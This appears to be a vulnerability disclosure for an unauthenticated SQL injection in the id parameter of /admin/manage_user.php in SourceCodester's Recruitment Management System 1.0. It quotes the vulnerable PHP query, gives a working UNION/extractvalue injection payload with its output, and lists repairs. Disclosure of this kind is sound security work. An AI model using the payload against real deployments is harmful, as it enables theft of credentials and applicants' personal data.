# SourceCodester Recruitment Management System using PHP/MySQL 1.0 /admin/manage_user.php?id= SQL injection (Unauthenticated, error-based)

# NAME OF AFFECTED PRODUCT(S)

- Recruitment Management System using PHP/MySQL

## Vendor Homepage

- https://www.sourcecodester.com/php/14473/recruitment-management-system-using-phpmysql-source-code.html

# AFFECTED AND/OR FIXED VERSION(S)

## submitter

- qwer1230011108

## Vulnerable File

- /admin/manage_user.php (+manage_vacancy.php, view_vacancy.php, view_application.php, manage_application.php)

## VERSION(S)

- 1.0 (current public download, 2026-12)

## Software Link

- https://www.sourcecodester.com/download-code?nid=14473

# PROBLEM TYPE

## Vulnerability Type

- SQL injection (Unauthenticated, error-based via extractvalue) — CWE-89

## Root Cause

- A SQL injection vulnerability was found in the administrative fragment files of the 'Recruitment Management System using PHP/MySQL' project. The fragments are directly web-accessible without session validation and interpolate the `id` GET parameter directly into the SQL statement:

```php
// admin/manage_user.php:4
$user = $conn->query("SELECT * FROM users where id =".$_GET['id']);
```

## Impact

- Attackers can extract arbitrary database content without credentials (verified error-based extraction of the MySQL version via extractvalue; the same channel yields administrator credential material and all applicant personal data), posing a serious threat to applicant privacy and system security.

# DESCRIPTION

- During the security review of "Recruitment Management System using PHP/MySQL", a critical SQL injection vulnerability was discovered in the "/admin/manage_user.php" file. The `id` parameter is concatenated into the query without parameter binding, and the fragment performs no session validation. Immediate remedial measures are needed.

# No login or authorization is required to exploit this vulnerability

# Vulnerability details and POC

## Vulnerability location:

- `id` parameter (GET)

## Payload:

```
GET /admin/manage_user.php?id=1 UNION SELECT 1,extractvalue(1,concat(0x7e,version(),0x7e)),3,4,5,6,7,8,9,10
-> XPATH error echoes: ~8.0.12~
```

Local instance http://127.0.0.1:8166/ — no cookies sent, all requests to 127.0.0.1 only. Transcript: `poc.txt` (reproduce: `python -I _rms_poc.py`).

## The following are screenshots of some specific information obtained from testing and running with the verification script:

```bash
    python -I _rms_poc.py
```

![未认证直访 manage_user（真实系统页面）](img/f01-manage-user-unauth.png)

# Suggested repair

1. **Use prepared statements and parameter binding** for every id lookup.
2. **Session-protect /admin/ fragments** — direct URL access must be refused.
3. **Suppress database error output** in responses; log server-side only.
4. **Regular security audits** of the shared template family.
